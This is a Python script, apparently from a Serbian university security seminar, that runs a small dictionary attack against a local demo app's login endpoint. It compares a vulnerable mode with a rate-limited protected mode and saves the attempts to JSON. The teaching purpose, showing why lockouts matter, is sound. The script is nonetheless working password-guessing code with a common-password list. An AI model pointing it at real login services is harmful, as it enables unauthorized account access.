"""
Brute-force alat — praktični deo seminarskog rada iz predmeta
"Zaštita računarskih sistema".

NAMENA: Alat demonstrira kako napadač može da pogađa lozinku velikim brojem
pokušaja prijave (rečnik napad / dictionary attack) na sopstvenu, lokalno
pokrenutu demo aplikaciju (app/app.py). Alat NIJE namenjen i NE SME se
koristiti za napade na sisteme za koje korisnik nema eksplicitnu dozvolu
vlasnika sistema.

Alat radi u dva moda, da bi se uporedila efikasnost napada:
  1. protiv RANJIVE verzije aplikacije (bez ograničenja pokušaja)
  2. protiv ZAŠTIĆENE verzije aplikacije (sa rate limitingom)

Pokretanje:
    python brute_force.py --target marko --mode vulnerable
    python brute_force.py --target marko --mode protected
    python brute_force.py --target petar --mode vulnerable   # jaka lozinka - kontrolni primer
"""

import argparse
import json
import time
import requests
import sys
from datetime import datetime

BASE_URL = "http://127.0.0.1:5000"

# Mala rečnik lista najčešće korišćenih (i namerno slabih) lozinki.
# Spisak je svesno mali i koristi se ISKLJUČIVO na sopstvenoj demo aplikaciji
# sa unapred poznatim test-lozinkama, radi ilustracije principa napada.
WORDLIST = [
    "123456", "password", "lozinka", "qwerty", "111111",
    "12345678", "abc123", "123123", "admin", "letmein",
    "iloveyou", "1234", "monkey", "dragon", "1q2w3e4r",
    "sunshine", "master", "welcome", "shadow", "ashley",
]


def attempt_login(session: requests.Session, username: str, password: str, mode: str):
    """Pokušava jednu prijavu i vraća (uspeh: bool, http_status: int, poruka: str)."""
    try:
        resp = session.post(
            f"{BASE_URL}/api/login",
            params={"mode": mode},
            json={"username": username, "password": password},
            timeout=5,
        )
        data = resp.json()
        return data.get("success", False), resp.status_code, data.get("message", "")
    except requests.exceptions.RequestException as e:
        return False, 0, f"Greška u konekciji: {e}"


def run_attack(target_user: str, mode: str, wordlist=None, delay: float = 0.0):
    wordlist = wordlist or WORDLIST
    session = requests.Session()
    results = []

    print(f"\n{'='*60}")
    print(f"  BRUTE-FORCE DEMONSTRACIJA")
    print(f"  Cilj (korisničko ime): {target_user}")
    print(f"  Režim aplikacije:      {mode.upper()}")
    print(f"  Broj reči u rečniku:   {len(wordlist)}")
    print(f"{'='*60}\n")

    start = time.time()
    found_password = None
    locked_at_attempt = None

    for i, password in enumerate(wordlist, start=1):
        success, status, message = attempt_login(session, target_user, password, mode)
        elapsed = round(time.time() - start, 2)

        results.append({
            "attempt": i,
            "password_tried": password,
            "success": success,
            "http_status": status,
            "message": message,
            "elapsed_seconds": elapsed,
        })

        status_label = "USPEH" if success else ("ZAKLJUČANO" if status == 429 else "neuspešno")
        print(f"[{i:02d}] lozinka='{password:<15}' -> {status_label:<12} ({elapsed}s) | {message}")

        if status == 429 and locked_at_attempt is None:
            locked_at_attempt = i

        if success:
            found_password = password
            break

        if delay:
            time.sleep(delay)

    duration = round(time.time() - start, 2)

    print(f"\n{'-'*60}")
    if found_password:
        print(f"REZULTAT: Lozinka pogođena! '{found_password}' "
              f"(pokušaj #{len(results)}, vreme: {duration}s)")
    elif locked_at_attempt:
        print(f"REZULTAT: Nalog zaključan posle {locked_at_attempt}. pokušaja — "
              f"napad zaustavljen merom zaštite (vreme do zaključavanja: {duration}s)")
    else:
        print(f"REZULTAT: Lozinka NIJE pronađena u rečniku od {len(wordlist)} reči "
              f"(vreme: {duration}s)")
    print(f"{'-'*60}\n")

    summary = {
        "target_user": target_user,
        "mode": mode,
        "wordlist_size": len(wordlist),
        "total_attempts": len(results),
        "duration_seconds": duration,
        "password_found": found_password,
        "locked_at_attempt": locked_at_attempt,
        "timestamp": datetime.now().isoformat(timespec="seconds"),
        "details": results,
    }
    return summary


def save_results(summary: dict, path: str):
    with open(path, "w", encoding="utf-8") as f:
        json.dump(summary, f, ensure_ascii=False, indent=2)
    print(f"Detaljni rezultati sačuvani u: {path}")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Brute-force demonstracija (seminarski rad - ZRS)")
    parser.add_argument("--target", default="marko", help="Korisničko ime cilja (marko, ana, petar)")
    parser.add_argument("--mode", choices=["vulnerable", "protected"], default="vulnerable",
                         help="Režim demo aplikacije protiv koje se izvodi napad")
    parser.add_argument("--delay", type=float, default=0.0, help="Pauza između pokušaja (sekunde)")
    parser.add_argument("--out", default=None, help="Putanja za čuvanje JSON rezultata")
    args = parser.parse_args()

    summary = run_attack(args.target, args.mode, delay=args.delay)

    out_path = args.out or f"results_{args.target}_{args.mode}.json"
    save_results(summary, out_path)
